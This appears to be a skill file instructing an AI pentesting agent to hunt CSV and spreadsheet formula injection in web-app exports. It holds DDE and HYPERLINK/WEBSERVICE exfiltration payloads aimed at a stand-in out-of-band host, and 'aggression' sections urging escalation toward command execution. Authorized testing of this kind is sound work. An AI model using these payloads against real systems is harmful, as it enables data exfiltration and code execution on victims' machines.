---
name: hunt-csv-injection
part: test
description: "Hunt spreadsheet formula injection in CSV, XLSX and PDF exports. Tests =, +, -, @, tab and CR prefixes, HYPERLINK and DDE payloads, then proves execution or data exfiltration in the exported file."
author: Muhammad Arslan Akhtar
license: MIT
platforms: [linux]
---

# hunt-csv-injection: formula injection

## MISSION
Find an export that writes user-controlled text into a spreadsheet cell without escaping formula prefixes. Prove that opening the file evaluates a formula, leaks data, or executes an external request.

## IRON RULES
1. Find every export: CSV, XLSX, TSV, PDF table, invoice, report.
2. Put the payload in a field that reaches the cell, not only the filename.
3. Test `=`, `+`, `-`, `@`, tab, CR and leading spaces.
4. Use a benign arithmetic canary first (`=1+1`), then a data payload.
5. HYPERLINK and DDE payloads need a spreadsheet that evaluates them.
6. Screenshot the formula bar, not only the rendered cell.
7. Raw CSV evidence and spreadsheet evidence are different artifacts.

## DEPTH CONTRACT
- **L1** export found → **L2** payload reaches cell → **L3** formula evaluates → **L4** data exfil or command → **L5** cross-user exposure.
- Exhaustion: every text field, every export format, every separator and quote mode.
- Re-entry: new export, new field, new format.

## PAYLOADS
```text
=1+1
=HYPERLINK("https://oob.example/?d="&A1,"click")
=cmd|' /C calc'!A0
@SUM(1+1)
+1+1
-1+1
=WEBSERVICE("https://oob.example/?d="&A1)
```

## PIPELINE
```bash
T=target.tld; O="$HOME/recon/$T"; C="$O/csv"; mkdir -p "$C"
curl -sk -b "$C/jar" "https://$T/export.csv" -o "$C/export.csv"
grep -nE '(^|,)"?[=+@-]' "$C/export.csv" > "$C/formula-hits.txt" || true
head -20 "$C/formula-hits.txt"
```

## GATES
| Gate | Signal | Action |
|---|---|---|
| A | value quoted with apostrophe | test quote mode, tab prefix, unicode |
| B | formula renders as text | check import mode, try XLSX |
| C | formula evaluated | capture formula bar and output |
| D | HYPERLINK blocked | try WEBSERVICE, DDE, external image |
| E | export requires role | test lower role and second tenant |

## OUTPUT
```
$O/csv/export.csv
$O/csv/formula-hits.txt
$O/csv/screenshot-formula.png
```

## EVIDENCE AND FALSE-POSITIVE DISCIPLINE

1. **A finding is a request and a response and a control.** Without the control that rules out the benign explanation, it is a hypothesis.
2. **Label the evidence.** OBSERVED, DERIVED, INFERRED, HYPOTHESIS. Never let an inference inherit the label of an observation.
3. **A 200 is not success.** Parse the body. An error body, a silent discard or an empty list is a failure, and many APIs return 200 with all three.
4. **Minimum proof.** One record plus a count, never a bulk extract, never another tenant's data beyond what proves the class.
5. **No impact, no finding.** If it cannot chain to an asset and cannot demonstrate a consequence, it is a note, and notes do not go in the report.

## INPUTS — collect before you test

This class is not testable from a payload list alone. Gather the material first; a test without it is a guess. Shared map: `docs/FEEDERS.md`.

| Source | Take | Why |
| engine state | `state/params.txt`, `urls/`, `mine/` | the injectable parameter surface |
| vault | `Overview.md`, prior injection findings, `Chains/` | what was tried and what fired |
| JS and source | handlers, route tables, bundles with source maps | where the value is consumed |
| error bodies | full stack traces, verbose errors, DB/ORM hints | the parser and the engine |
| WAF notes | blocked payload log | which filter shape is already known |

If a row is empty, that is the finding: write the gap in the ledger and route it. The vault already knows part of this; read `Targets/<t>/Overview.md` before the bundle, and write the result back through `obsidian-memory` so the next session starts from context, not from zero.

## ROUTING AND BOUNDARY

**This skill owns:** Hunt spreadsheet formula injection in CSV, XLSX and PDF exports.

**It does not:** escalate, chain, prove or report. Those belong to the skills below, and a confirmed result must leave this skill immediately.

| If you need | Load |
|---|---|
| the finding is confirmed and needs to get stronger | `escalation-on-landing` |
| the payload will not land | `exploit-completion` |
| the same shape should be checked elsewhere | `hunt-variant` |
| two findings should combine | `chain-hunt` |
| it needs formal proof | `verification-gate` |
| the campaign needs one path to an asset | `total-kill` |
| too many weak leads to rank | `impact-first` |
| something untested is suspected | `what-did-imiss` |

## AGGRESSION HOOK

A true statement is a waypoint, not a result. An SQL boolean is a waypoint to auth bypass or data. A `7*7` is a waypoint to engine fingerprint, config read, then command execution. A file read is a waypoint to log poisoning, wrapper chains and credentials. Push until the class reaches an asset, or record the exact bar that stops it.

**Escalation handoff:** on any confirmed result, load `escalation-on-landing` and open a ledger row before anything else. If the campaign needs a single path to an asset rather than another finding, load `total-kill`.

**Planner output:** `state/tests/hunt-csv-injection/results.jsonl`, one row per test with `surface`, `test`, `result`, `confidence`, `next_skill`.


## CONFIRMATION (hard)

A finding is `confirmed` only when all three exist in the same step: the request and response in `raw/`, the `evidence:` path, and a dedup verdict (`distinct | same-root-cause | duplicate`). Otherwise it stays a lead.

## HANDOFF
File download -> `hunt-file-upload`; PII -> `info-disclosure`; report -> `report-director`.
## FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit, send or share the report, an email, a message or a link.
- Prepare the package and stop at READY_FOR_OPERATOR_REVIEW.

## SCOPE AND RATE

- Authorized engagements only, inside the program's declared scope. Gathering may be broad; testing stays inside the boundary.
- No denial of service, no stress, no volumetric testing.
- Space requests. Record throttling rather than fighting it.
- Test only with accounts we own, and record which account produced each result.
- Stop and record on repeated 5xx or service degradation.

## AGGRESSION ENRICHMENT (formula execution)
- **Prefixes:** `=`, `+`, `-`, `@`, tab `	`, CR, and leading space variants.
- **Payloads:** `=HYPERLINK("http://OAST/?x")`, `=cmd|'/c calc'!A0` (DDE), `=1+1` (benign marker), `=WEBSERVICE(...)`.
- **Sinks:** CSV/XLSX export, list import, invoice/report PDF, admin exports.
- **Proof:** open the exported file in a spreadsheet; command callback (OAST) or calc launch; record the raw cell.
| Gate | Signal | Action |
|---|---|---|
| cell stored raw with `=` | formula candidate | export + open |
| sanitizer strips `=` | try `+`,`-`,`@`,tab | keep |
| OAST hit from formula | exfil-capable | escalate |

## RECURSIVE HUB LOOP
Each prefix/sink -> row -> `aiyzen-hub feed`; re-read leads before the next. A working formula with OAST is a medium+ evidence; escalate to chain for admin-context exports.

## HANDOFF (mandatory)

1. **Hub / Obsidian (auto-synced)** - the hub must reflect this skill's result before you yield. Run `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/skill_sync.py --target <t>` (the `vault-autosync` plugin also runs it on stop/session-idle, so it updates without being told). It writes the node to [[Work Hub]] and [[Targets/<target>/...]] with provenance (source + evidence). If a run ends without this, the NEXT skill's start gate `vault_guard.py` fails with an ERROR and a HINT to run skill_sync.
2. **AIYZEN-HUB (auto: full VAULT-TREE feed, ALL backends)** - before yielding run `aiyzen-hub feed <t>` (fallback `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/hub_all.py --target <t>`). It aggregates this skill's output into `state/leads.jsonl` + [[Targets/<target>/Leads Hub]] and mirrors the FULL vault TREE (dirs + every note) to EVERY hub: PRIMARY = Obsidian vault + SilverBullet desktop (space = same vault, zero-copy) + SilverBullet web mirror; MIRRORS = SiYuan doc tree, Trilium tree; plus Neo4j ingest+paths, hub app, HackMap - so each one can build its own nodes and interconnect. The feed is IDEMPOTENT: it reuses the existing notebook/parent/note set and rebuilds children, never appends duplicates. Every 5 test rounds the loop re-runs it. No lead stays only in chat.
**MANDATORY on every run (any session, after any restart):** DISK-FIRST - write `state/tests/<skill>/report.md` + `report.json` + `raw/` BEFORE feeding; every download goes to disk. LOOP - in a category loop call `category_loop.py next/advance`; a silent/failed subagent = round zero (rerun on another free model). MONITOR - after each landing run `loop_monitor.py --target <t>` (exit 1 = anomaly + hint) and `lead_categorizer.py --target <t>` for new leads. DIRECTION - persist every verdict/gate/next lever with `direction_note.py --target <t> "<note>"` (vault Direction.md) and link leads via `--lead <id>`. ESCALATE - total-kill standard: keep every finding open until Critical/P1; Medium/Low are unfinished. A close needs two different-premise loops + a named gate; quality over quantity (one proven Critical over ten Mediums); set `total_kill: true` in findings.jsonl only when proven; log every attempt with `escalation_log.py` (premise/test/result/gate) or it did not happen. TOP - read `Brain/TOP.md` (or `hub_store.py --top`) first: ranked findings, escalation gaps, chains, coverage; ADVISOR - operator-invoked only: run `aiyzen advisor --project <task dir>` when the operator asks, then consume its .json actionable_leads; never auto-launch or daemonize it. SUBQ COUNCIL - the hourly subq-council tick (Savant 1.4 full-snapshot survey + Snap 1.3 top-10 decision) reads this handoff's hub/brain/state; on the operator's `subq tick` or the hourly automation run `scripts/subq_sync.py --project <dir>` (no-op when the snapshot hash is unchanged, `--now` forces). BRAIN - run `hub_feeder.py --target <t> --ensure` (starts the background DB feeder) then `--once` to sync now; the per-project DB lives inside the vault (`<vault>/Brain/hub.kuzu` + `hub.duckdb`) and auto-derives findings, escalation gaps, blast radius, chain candidates, coverage gaps and what-did-i-miss notes.
3. **Next owner** - `escalation-on-landing` has FULL read access to the whole campaign directory (`state/`, `urls/`, `mine/`, `recon/`, `findings/`, `audit/`, evidence) AND the AIYZEN-HUB state (`state/leads.jsonl`, `state/lead_graph.json`, `state/neo4j_paths.json`, [[Targets/<target>/Leads Hub]]) before it starts - never a slice. Fallback owner is `campaign-autopilot` if the primary cannot run; route on the typed row (`next_skill`).
